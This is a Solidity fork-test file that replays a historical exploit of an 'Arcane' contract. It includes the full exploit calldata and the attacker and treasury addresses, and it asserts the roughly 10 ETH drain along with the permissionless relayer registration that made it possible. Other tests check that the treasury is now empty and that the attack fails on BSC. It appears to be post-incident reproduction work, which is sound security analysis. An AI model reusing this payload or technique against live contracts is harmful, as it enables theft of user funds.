// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function deal(address, uint256) external;
    function envOr(string calldata, string calldata) external view returns (string memory);
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IRelayerManager {
    function registerRelayer(address _relayerAddress) external;
    function activeRelayers(address) external view returns (bool);
    function disabledRelayers(address) external view returns (bool);
    function relayerToOwner(address) external view returns (address);
}
interface IArcane { function balanceOf(address, address) external view returns (uint256); }
contract Exploit383FreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ARCANE = 0x657CcB845c12eb0Fcb68B34da98C55cd83736170;
    address constant TREASURY = 0xCf3eFCF158Da8017549C963541ba43C08cbe3163;
    address constant RELAYER_MANAGER = 0xCE1B18491546bcc694E7956A70A018E76FdeeeA8;
    address constant ATTACKER = 0x0eac5EA40EAC494d2446FaFb6375433FFcF189Ba;
    address constant FEE_RECIPIENT = 0xdf5888F30a4A99BD23913ae002D5aF4DBf0502B4;
    address constant ETH_SENTINEL = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant TOKEN_0X0 = 0x5a3e6A77ba2f983eC0d371ea3B475F8Bc0811AD5;
    address constant ARC_IMPL_ETH = 0x92728968236cf856503AC4A15C21eBF1d7539fe7;
    address constant ARC_IMPL_BSC = 0x889a6F9323cd9186F7aEeF4f235E0C7A0D1F3c4A;
    bytes constant EXPLOIT_CALLDATA = hex"89f524e6000000000000000000000000eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000001400000000000000000000000000000000000000000000000008b3fd2cec22046920000000000000000000000000eac5ea40eac494d2446fafb6375433ffcf189ba00000000000000000000000000000000000000000000000000000000000001a0000000000000000000000000000000000000000000000000000000000000022000000000000000000000000000000000000000000000000000000000000002e000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000eac5ea40eac494d2446fafb6375433ffcf189ba000000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008b3fd2cec22046920000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000001bcba0006704c062ed8a17c5333978c7238e0310c63e666beb18e618f064e40d0b376e725384cc22d9470e4f1b5c4dbb90f38ec32f72a4f7ed8f69c9a7776bf13700000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000000a0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000060000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000000a00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000140eac5ea40eac494d2446fafb6375433ffcf189ba000000000000000000000000";
    receive() external payable {}

    function test_historicalExploitReplay_block26373089() public {
        vm.createSelectFork(vm.envOr("ETH_FORK_RPC", string("REDACTED")), 26373089);
        uint256 treasBefore = TREASURY.balance;
        uint256 attBefore = ATTACKER.balance;
        uint256 feeBefore = FEE_RECIPIENT.balance;
        require(IArcane(ARCANE).balanceOf(ATTACKER, ETH_SENTINEL) == 0, "internal bal not 0");
        require(treasBefore == 10033970280266745490, "pre-exploit treasury value mismatch");
        vm.prank(ATTACKER);
        (bool ok, ) = ARCANE.call(EXPLOIT_CALLDATA);
        require(ok, "exploit replay failed");
        require(treasBefore - TREASURY.balance == 10033970280266745490, "treasury debit mismatch");
        require(ATTACKER.balance - attBefore == 9943664547744344781, "attacker net mismatch");
        require(FEE_RECIPIENT.balance - feeBefore == 90305732522400709, "fee mismatch");
        require(IArcane(ARCANE).balanceOf(ATTACKER, ETH_SENTINEL) == 0, "internal ledger changed");
    }

    function test_permissionlessRegistration_block26373087() public {
        vm.createSelectFork(vm.envOr("ETH_FORK_RPC", string("REDACTED")), 26373087);
        require(IRelayerManager(RELAYER_MANAGER).relayerToOwner(ATTACKER) == address(0), "already registered");
        require(IERC20(TOKEN_0X0).balanceOf(ATTACKER) >= 100000000000000, "attacker below min 0x0");
        vm.prank(ATTACKER);
        IRelayerManager(RELAYER_MANAGER).registerRelayer(ATTACKER);
        require(IRelayerManager(RELAYER_MANAGER).activeRelayers(ATTACKER), "not active");
        require(IRelayerManager(RELAYER_MANAGER).relayerToOwner(ATTACKER) == ATTACKER, "owner mismatch");
        require(!IRelayerManager(RELAYER_MANAGER).disabledRelayers(ATTACKER), "disabled");
    }

    function test_freshPin_block26741009_treasuryEmpty() public {
        vm.createSelectFork(vm.envOr("ETH_FORK_RPC", string("REDACTED")), 26741009);
        require(TREASURY.balance == 0, "treasury ETH not zero");
        require(IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7).balanceOf(TREASURY) == 0, "USDT nonzero");
        require(IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48).balanceOf(TREASURY) == 0, "USDC nonzero");
        require(IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2).balanceOf(TREASURY) == 0, "WETH nonzero");
        require(IERC20(TOKEN_0X0).balanceOf(TREASURY) == 0, "0x0 nonzero");
        require(keccak256(ARC_IMPL_ETH.code) != bytes32(0), "impl no code");
    }

    function test_bscPin_block142304835_relayerRegistrationBlocked() public {
        vm.createSelectFork(vm.envOr("BSC_FORK_RPC", string("https://bsc-mainnet.public.blastapi.io")), 142304835);
        require(TOKEN_0X0.code.length == 0, "0x0 token unexpectedly has code on BSC");
        require(ARC_IMPL_BSC.code.length == 19978, "unexpected BSC arcane impl code size");
        require(TREASURY.balance == 303101701766392237, "BSC treasury BNB changed");
        require(IERC20(0x55d398326f99059fF775485246999027B3197955).balanceOf(TREASURY) == 15181099558740659721, "USDT bal");
        require(IERC20(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d).balanceOf(TREASURY) == 9390448237949343945, "USDC bal");
        address caller = address(0x1111111111111111111111111111111111111111);
        vm.prank(caller);
        (bool okReg, bytes memory regRet) = RELAYER_MANAGER.call(abi.encodeWithSignature("registerRelayer(address)", caller));
        require(!okReg, "registerRelayer unexpectedly succeeded");
        require(regRet.length == 0, "expected empty revert (non-contract token call)");
        vm.prank(caller);
        (bool okCall, bytes memory ret) = ARCANE.call(EXPLOIT_CALLDATA);
        require(!okCall, "transferFromMultiple unexpectedly succeeded");
        require(ret.length == 4 && bytes4(ret) == bytes4(0x0ebd3782), "unexpected revert selector for non-relayer");
        vm.prank(0x9629E0FC8A35E1B99de76699bA83BB3734DE79cc);
        (bool okOwner, bytes memory ret2) = ARCANE.call(EXPLOIT_CALLDATA);
        require(!okOwner, "owner transferFromMultiple unexpectedly succeeded");
        require(ret2.length == 4 && bytes4(ret2) == bytes4(0x0ebd3782), "unexpected owner revert selector");
    }
}
